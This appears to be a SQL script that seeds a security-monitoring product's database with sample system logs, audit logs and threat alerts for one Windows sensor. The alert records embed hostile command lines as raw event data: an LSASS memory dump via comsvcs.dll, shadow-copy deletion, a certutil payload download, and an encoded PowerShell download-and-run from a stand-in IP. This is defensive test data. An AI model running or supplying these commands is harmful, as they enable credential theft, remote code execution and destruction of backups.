-- VetraGuard Premium Security Telemetry, Alerts, and Logs Seeding Script
-- Seeds rich data for Client ID: 1, Sensor ID: 9 (NEDIEM / agent-erita6z0), and User ID: 1 (superadmin@vetraguard.local)

-- Clear old data to prevent duplication
DELETE FROM alerts WHERE sensor_id = 9;
DELETE FROM system_logs WHERE client_id = 1;
DELETE FROM audit_logs WHERE client_id = 1;

--------------------------------------------------------------------------------
-- 1. SEED SYSTEM LOGS (System operational events)
--------------------------------------------------------------------------------
INSERT INTO system_logs (client_id, level, component, message, context, error_code, created_at)
VALUES 
('1', 'info', 'system', 'VetraGuard Ingestion service started successfully on port 8883', '{"service": "pulse-broker", "protocol": "MQTT/TLS"}', NULL, NOW() - INTERVAL '3 hours'),
('1', 'info', 'detection', 'ML threat classification models loaded into memory successfully', '{"models": ["network_clf.pkl", "process_clf.pkl"], "total_size_mb": 42.8}', NULL, NOW() - INTERVAL '2 hours 55 minutes'),
('1', 'info', 'detection', 'Loaded 20 host signature rules and 15 network signature rules from disk', '{"directory": "config/rules", "host_rules_count": 20, "network_rules_count": 15}', NULL, NOW() - INTERVAL '2 hours 50 minutes'),
('1', 'info', 'system', 'Sigma rule sync thread initialized. Fetching approved community signatures...', '{"interval_minutes": 60, "source": "github.com/SigmaHQ/sigma"}', NULL, NOW() - INTERVAL '2 hours 45 minutes'),
('1', 'info', 'ingestion', 'New sensor registered: NEDIEM (OS: Windows, IP: 192.168.1.104)', '{"sensor_id": 9, "hostname": "NEDIEM", "serial_number": "agent-erita6z0", "version": "1.0.2"}', NULL, NOW() - INTERVAL '2 hours 15 minutes'),
('1', 'info', 'ingestion', 'First telemetry batch received from sensor 9 (batch sequence: 1001)', '{"sensor_id": 9, "batch_id": 1001, "events_count": 28}', NULL, NOW() - INTERVAL '2 hours 10 minutes'),
('1', 'info', 'detection', 'Rule evaluation completed for batch 1001. 0 matches detected. 28 benign events logged.', '{"sensor_id": 9, "batch_id": 1001, "benign_count": 28, "alert_count": 0}', NULL, NOW() - INTERVAL '2 hours 10 minutes'),
('1', 'info', 'threat_intel', 'Threat Intelligence background fetcher pulled 1,420 active IoCs from AlienVault OTX', '{"provider": "AlienVault OTX", "ips_fetched": 850, "hashes_fetched": 570}', NULL, NOW() - INTERVAL '1 hour 45 minutes'),
('1', 'warn', 'detection', 'Potential brute-force pattern observed on remote sensor NEDIEM (5 failed SSH login events in 10s)', '{"sensor_id": 9, "source_ip": "198.51.100.42", "target_user": "administrator", "attempts": 5}', NULL, NOW() - INTERVAL '1 hour 20 minutes'),
('1', 'info', 'alerting', 'Security Alert generated for Sensor 9 (Rule ID: HOST-003, Severity: medium)', '{"alert_id": "9005", "rule_id": "HOST-003", "sensor_id": 9}', NULL, NOW() - INTERVAL '1 hour 15 minutes'),
('1', 'info', 'detection', 'Real-time ML Model inference completed for process execution on NEDIEM (Confidence: 98.4%)', '{"process": "MiniDump.exe", "ml_class": "CredentialDumping", "score": 0.984}', NULL, NOW() - INTERVAL '45 minutes'),
('1', 'error', 'ingestion', 'Failed to parse telemetry payload: Invalid JSON structure in batch 1042', '{"sensor_id": 9, "batch_id": 1042, "raw_length": 1420}', 'ERR_JSON_PARSE', NOW() - INTERVAL '30 minutes'),
('1', 'info', 'system', 'Heartbeat monitor completed automatic check. All 7 offline/decommissioned sensors flagged correctly.', '{"active_sensors": 1, "offline_sensors": 1, "decommissioned_sensors": 5}', NULL, NOW() - INTERVAL '5 minutes');

--------------------------------------------------------------------------------
-- 2. SEED AUDIT LOGS (User console actions)
--------------------------------------------------------------------------------
INSERT INTO audit_logs (client_id, user_id, action, resource, method, path, status_code, ip_address, user_agent, result, created_at)
VALUES 
('1', 1, 'User Login', 'Auth', 'POST', '/api/v1/auth/login', 200, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '3 hours'),
('1', 1, 'Download Setup Wizard', 'Agent', 'GET', '/api/v1/sensors/setup/download', 200, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '2 hours 30 minutes'),
('1', 1, 'Generate Provisioning Token', 'Sensor', 'POST', '/api/v1/sensors/provision-token', 201, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '2 hours 25 minutes'),
('1', 1, 'Auto-Register Sensor', 'Sensor', 'POST', '/api/v1/sensors/auto-register', 201, '192.168.1.104', 'PulseAgent/1.0.2', 'success', NOW() - INTERVAL '2 hours 15 minutes'),
('1', 1, 'View Sensor Details', 'Sensor', 'GET', '/api/v1/sensors/9', 200, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '2 hours 12 minutes'),
('1', 1, 'Update Alarm Notification Settings', 'Settings', 'PUT', '/api/v1/settings/notifications', 200, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '2 hours'),
('1', 1, 'Acknowledge Alert', 'Alert', 'PATCH', '/api/v1/alerts/9005/status', 200, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '1 hour 10 minutes'),
('1', 1, 'Enable Live Charts Stream', 'Telemetry', 'GET', '/api/v1/telemetry/events', 200, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '45 minutes'),
('1', 1, 'Decommission Legacy Sensor', 'Sensor', 'DELETE', '/api/v1/sensors/8', 204, '192.168.1.5', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0', 'success', NOW() - INTERVAL '30 minutes');

--------------------------------------------------------------------------------
-- 3. SEED ALERTS (Enterprise Threat Alerts)
--------------------------------------------------------------------------------
INSERT INTO alerts (client_id, sensor_id, signature_id, severity, current_state, title, description, context, detected_at, created_at, updated_at)
VALUES 
-- Alert 1 (Critical): LSASS Memory Dump
('1', 9, 1009, 'critical', 'new', 'LSASS Memory Dumping', 
 'LSASS process memory access detected - credential theft attempt via comsvcs.dll. Attackers dump the Local Security Authority Subsystem Service (LSASS) process memory to retrieve domain credentials.',
 '{
   "rule_id": "HOST-009",
   "event_type": "process_created",
   "sensor_type": "host",
   "source_ip": "192.168.1.104",
   "destination_ip": null,
   "mitre_attack": {
     "tactic": "Credential Access",
     "technique": "T1003.001 - OS Credential Dumping: LSASS Memory"
   },
   "detection_source": "hybrid",
   "ml_class": "CredentialDumping",
   "ml_confidence": 0.984,
   "recommended_actions": [
     "IMMEDIATE: Isolate NEDIEM from the network",
     "Kill process: rundll32.exe comsvcs.dll, MiniDump",
     "Force domain-wide password resets for all active sessions on NEDIEM",
     "Perform a full endpoint antivirus scan"
   ],
   "raw_event": {
     "user": "NT AUTHORITY\\SYSTEM",
     "details": "lsass process memory read dump",
     "event_type": "process_created",
     "process_id": 4821,
     "process_name": "rundll32.exe",
     "command_line": "C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 784 C:\\Windows\\Temp\\lsass.dmp full",
     "parent_process_id": 921
   }
 }', NOW() - INTERVAL '42 minutes', NOW() - INTERVAL '42 minutes', NOW()),

-- Alert 2 (Critical): Shadow Copy Deletion (Ransomware Sign)
('1', 9, 1007, 'critical', 'new', 'Shadow Copy Deletion',
 'Volume shadow copies deleted via vssadmin.exe - critical indicator of ransomware activity aiming to inhibit system recovery and prevent offline backups.',
 '{
   "rule_id": "HOST-007",
   "event_type": "process_created",
   "sensor_type": "host",
   "source_ip": "192.168.1.104",
   "mitre_attack": {
     "tactic": "Impact",
     "technique": "T1490 - Inhibit System Recovery"
   },
   "detection_source": "rule",
   "recommended_actions": [
     "IMMEDIATE: Isolate NEDIEM from network. Ransomware encryption cycle might be in progress.",
     "Stop and terminate the encrypting process",
     "Assess volume shadow copy storage status via command line",
     "Audit security logs for mass file modification events"
   ],
   "raw_event": {
     "user": "LocalAdmin",
     "event_type": "process_created",
     "process_id": 5012,
     "process_name": "vssadmin.exe",
     "command_line": "vssadmin.exe delete shadows /all /quiet",
     "parent_process_id": 4821
   }
 }', NOW() - INTERVAL '40 minutes', NOW() - INTERVAL '40 minutes', NOW()),

-- Alert 3 (High): Certutil File Download
('1', 9, 1016, 'high', 'new', 'Certutil/BITSAdmin Download',
 'Living-off-the-land binary certutil.exe used to download an executable payload from an external domain. This evasion method is commonly used to bypass network filters.',
 '{
   "rule_id": "HOST-016",
   "event_type": "process_created",
   "sensor_type": "host",
   "source_ip": "192.168.1.104",
   "destination_ip": "198.51.100.77",
   "mitre_attack": {
     "tactic": "Defense Evasion",
     "technique": "T1218 - System Binary Proxy Execution"
   },
   "detection_source": "hybrid",
   "ml_class": "Infiltration",
   "ml_confidence": 0.892,
   "recommended_actions": [
     "Inspect the downloaded payload file at C:\\Users\\Public\\update.exe",
     "Check reputation of destination IP 198.51.100.77",
     "Block destination domain or IP on edge firewall",
     "Review parent process of certutil.exe"
   ],
   "raw_event": {
     "user": "LocalAdmin",
     "event_type": "process_created",
     "process_id": 3122,
     "process_name": "certutil.exe",
     "command_line": "certutil.exe -urlcache -f -split http://198.51.100.77/payload.exe C:\\Users\\Public\\update.exe",
     "parent_process_id": 1420
   }
 }', NOW() - INTERVAL '1 hour 25 minutes', NOW() - INTERVAL '1 hour 25 minutes', NOW()),

-- Alert 4 (High): Encoded PowerShell command
('1', 9, 1001, 'high', 'new', 'Suspicious Process Execution',
 'Suspicious process powershell.exe executed with an encoded command (-enc). Encoded scripts are regularly used by threat actors to conceal malicious PowerShell payloads.',
 '{
   "rule_id": "HOST-001",
   "event_type": "process_created",
   "sensor_type": "host",
   "source_ip": "192.168.1.104",
   "mitre_attack": {
     "tactic": "Execution",
     "technique": "T1059.001 - Command and Scripting Interpreter: PowerShell"
   },
   "detection_source": "rule",
   "recommended_actions": [
     "Base64-decode the encoded script block command",
     "Inspect PowerShell event transcripts (Event ID 4104)",
     "Verify legitimacy of administrative script execution"
   ],
   "raw_event": {
     "user": "DomainAdmin",
     "event_type": "process_created",
     "process_id": 2189,
     "process_name": "powershell.exe",
     "command_line": "powershell.exe -NoP -NonI -W Hidden -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vMTk4LjUxLjEwMC43Ny9zY3JpcHQucHMnKQ==",
     "parent_process_id": 921
   }
 }', NOW() - INTERVAL '2 hours 10 minutes', NOW() - INTERVAL '2 hours 10 minutes', NOW()),

-- Alert 5 (Medium): C2 Port Outbound Connection
('1', 9, 1003, 'medium', 'acknowledged', 'Unauthorized Network Connection',
 'Suspicious outbound TCP connection to active command and control (C2) port 4444. This port is commonly associated with Metasploit payload handlers.',
 '{
   "rule_id": "HOST-003",
   "event_type": "connection_established",
   "sensor_type": "host",
   "source_ip": "192.168.1.104",
   "destination_ip": "198.51.100.77",
   "mitre_attack": {
     "tactic": "Command and Control",
     "technique": "T1071 - Application Layer Protocol"
   },
   "detection_source": "rule",
   "recommended_actions": [
     "Block outbound connections to destination port 4444",
     "Investigate process making connection: powershell.exe",
     "Perform host memory and active connection analysis"
   ],
   "raw_event": {
     "user": "LocalAdmin",
     "event_type": "connection_established",
     "source_ip": "192.168.1.104",
     "destination_ip": "198.51.100.77",
     "source_port": 50124,
     "destination_port": 4444,
     "protocol": "TCP"
   }
 }', NOW() - INTERVAL '1 hour 15 minutes', NOW() - INTERVAL '1 hour 15 minutes', NOW()),

-- Alert 6 (Low): Startup Folder Persistence
('1', 9, 1019, 'low', 'new', 'Startup Folder File Creation',
 'A shortcut or executable was created in the system Startup folder. Threat actors often drop payloads in the startup folder to ensure automatic execution when users log in.',
 '{
   "rule_id": "HOST-019",
   "event_type": "file_created",
   "sensor_type": "host",
   "source_ip": "192.168.1.104",
   "mitre_attack": {
     "tactic": "Persistence",
     "technique": "T1547.001 - Boot or Logon Autostart Execution: Startup Folder"
   },
   "detection_source": "rule",
   "recommended_actions": [
     "Review file properties and signature of C:\\Users\\Public\\Start Menu\\Programs\\Startup\\sysupdate.lnk",
     "Delete the file if not associated with authorized startup software"
   ],
   "raw_event": {
     "user": "NT AUTHORITY\\SYSTEM",
     "event_type": "file_created",
     "file_path": "C:\\Users\\Public\\Start Menu\\Programs\\Startup\\sysupdate.lnk",
     "operation": "CREATE",
     "process_name": "explorer.exe"
   }
 }', NOW() - INTERVAL '2 hours 2 minutes', NOW() - INTERVAL '2 hours 2 minutes', NOW());
